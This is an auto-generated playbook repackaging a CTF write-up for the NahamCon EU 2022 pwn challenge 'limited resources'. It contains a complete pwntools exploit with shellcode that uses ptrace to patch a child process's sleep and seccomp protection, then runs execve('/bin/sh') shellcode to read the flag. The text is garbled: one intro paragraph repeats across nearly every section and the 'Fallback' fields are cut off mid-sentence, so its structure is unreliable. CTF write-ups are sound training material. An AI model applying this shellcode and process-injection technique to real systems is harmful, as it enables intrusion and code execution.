# limited resources

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-285C260BDDDCFDCF`
> Repository: nobodyisnobody/write-ups
> Original path: NahamCon.EU.CTF.2022/pwn/limited_resources/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/NahamCon.EU.CTF.2022/pwn/limited_resources/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** NahamCon.EU.CTF.2022
**Difficulty:** 

## Description

was a pwn challenge from NahamCon EU CTF 2022. a relatively hard challenge, it only had 5 solves at the end of the ctf. the program has no PIE and only partial RELRO as you can see: when we launch it the program, after a small setup, immediatly fork, the child process is an endless loop that does almost nothing as you can see in the reversed C code: the child copy a string to a buffer on stack, then check if this buffer contains another string, in this case display a message, or exit..then sleep 1000 seconds, and loop indefinitely... pretty useless code as you can see.. the parent process is more interesting, it displays this menu: the option 1, allocate a memory of the wanted size with mmap

## Concept

was a pwn challenge from NahamCon EU CTF 2022. a relatively hard challenge, it only had 5 solves at the end of the ctf. the program has no PIE and only partial RELRO as you can see: when we launch it the program, after a small setup, immediatly fork, the child process is an endless loop that does almost nothing as you can see in the reversed C code: the child copy a string to a buffer on stack, then check if this buffer contains another string, in this case display a message, or exit..then sleep 1000 seconds, and loop indefinitely... pretty useless code as you can see.. the parent process is more interesting, it displays this menu: the option 1, allocate a memory of the wanted size with mmap

## Objective

Reproduce the documented solution for limited resources and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Limited resources
- Limited resources (command 2)
- exploit

## Tools

python, pwntools, checksec

## Phases

### exploitation: Limited resources

was a pwn challenge from NahamCon EU CTF 2022. a relatively hard challenge, it only had 5 solves at the end of the ctf. the program has no PIE and only partial RELRO as you can see: when we launch it the program, after a small setup, immediatly fork, the child process is an endless loop that does almost nothing as you can see in the reversed C code: the child copy a string to a buffer on stack, then check if this buffer contains another string, in this case display a message, or exit..then sleep

```c
{
    buffer = (char *)malloc(0x100uLL);
    while ( 1 )
    {
      strcpy(test_buffer, "Hello world!\n");
      if ( !strncmp(test_buffer, "Give me the flag!", 0x11uLL) )
        printf("I will not give you the flag!");
      cmp = strncmp(test_buffer, "exit", 4uLL);
      if ( !cmp )
        break;
      sleep(0x3E8u);
    }
  }
```

**Expected:** return the pid of the child.

**Fallback:** when we launch it the program, after a small setup, immediatly fork, the child process is an endless loop that does almost nothing as you can see in the reversed C code: the child copy a string to a buffer on stack, then check if this buffer contains another string, in this case display a message, o

### exploitation: Limited resources (command 2)

was a pwn challenge from NahamCon EU CTF 2022. a relatively hard challenge, it only had 5 solves at the end of the ctf. the program has no PIE and only partial RELRO as you can see: when we launch it the program, after a small setup, immediatly fork, the child process is an endless loop that does almost nothing as you can see in the reversed C code: the child copy a string to a buffer on stack, then check if this buffer contains another string, in this case display a message, or exit..then sleep

Documented artifact:
Enter the command you want to do:
1) Create Memory
2) Get Debug Informationn
3) Execute Code
4) Exit

**Expected:** return the pid of the child.

**Fallback:** when we launch it the program, after a small setup, immediatly fork, the child process is an endless loop that does almost nothing as you can see in the reversed C code: the child copy a string to a buffer on stack, then check if this buffer contains another string, in this case display a message, o

### exploitation: exploit

nobodyisnobody still on the pwning side of life..*

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

# patched binary version with shorter sleep
exe = ELF('./limited_resources_patched')

host, port = "challenge.nahamcon.com", "32422"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

sla('Exit\n','2')
pid = int(rcu('PID = ','\n'),10)
logleak('pid',pid)

shellc = asm('''
looping:

  mov ebp,%d		/* ebp = pid of child */
// ptrace(PTRACE_ATTACH,child,0,0)
  mov edi,0x10
  mov esi,ebp
  xor edx,edx
  xor r10,r10
  mov eax,101
  syscall

// wait a bit
  mov rcx,0xffffffff
wait:
  nop
  nop
  loop wait

/* patch program to remove jmp after call to sleep() */
/* ptrace(PTRACE_POKEDATA,chid, addr, data */
  mov edi,5
  mov esi,ebp
  mov edx,0x4018df
  mov r10,0xE800402090bf9090
  mov eax,101
  syscall

/* patch program to remove call to protectprogram() */
/* ptrace(PTRACE_POKEDATA,chid, addr, data */
  mov edi,5
  mov esi,ebp
  mov edx,0x401aa9
  mov r10,0x9090909090000000
  mov eax,101
  syscall

// ptrace(PTRACE_DETACH,child,0,0
  mov edi,0x11
  mov esi,ebp
  xor edx,edx
  xor r10,r10
  mov eax,101
  syscall

loopit:
 jmp loopit

format:
  .ascii "result = %%llx"
  .byte 10

''' % pid)

# create a RWX mem zone
sla('Exit\n','1')
sla('be?\n', '140000')
sla('y?\n', '7')
sla('de?\n', shellc)
# leak buffer address
buffer = int(rcu('at ', '\n'),16)
logleak('buffer at', buffer)

sla('Exit\n','3')
sla('code?\n', hex(buffer))

shellc2 = asm('''
	xor esi, esi
	push rsi
	mov rbx, 0x68732f2f6e69622f
	push rbx
	push rsp
	pop rdi
	imul esi
	mov al, 0x3b
	syscall
  ''')

# now the client is in menu loop
# but without call to seccomp before execute
sla('Exit\n','1')
sla('be?\n', '4096')
sla('y?\n', '7')
sla('de?\n', shellc2)

# send execve shellcode to client
shellc2_addr = int(rcu('at ', '\n'),16)
logleak('shellcode at', shellc2_addr)

sla('Exit\n','3')
sla('code?\n', hex(shellc2_addr))

# got flag
p.sendline('id;cat flag*')

p.interactive()
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `NahamCon.EU.CTF.2022/pwn/limited_resources/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/NahamCon.EU.CTF.2022/pwn/limited_resources/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
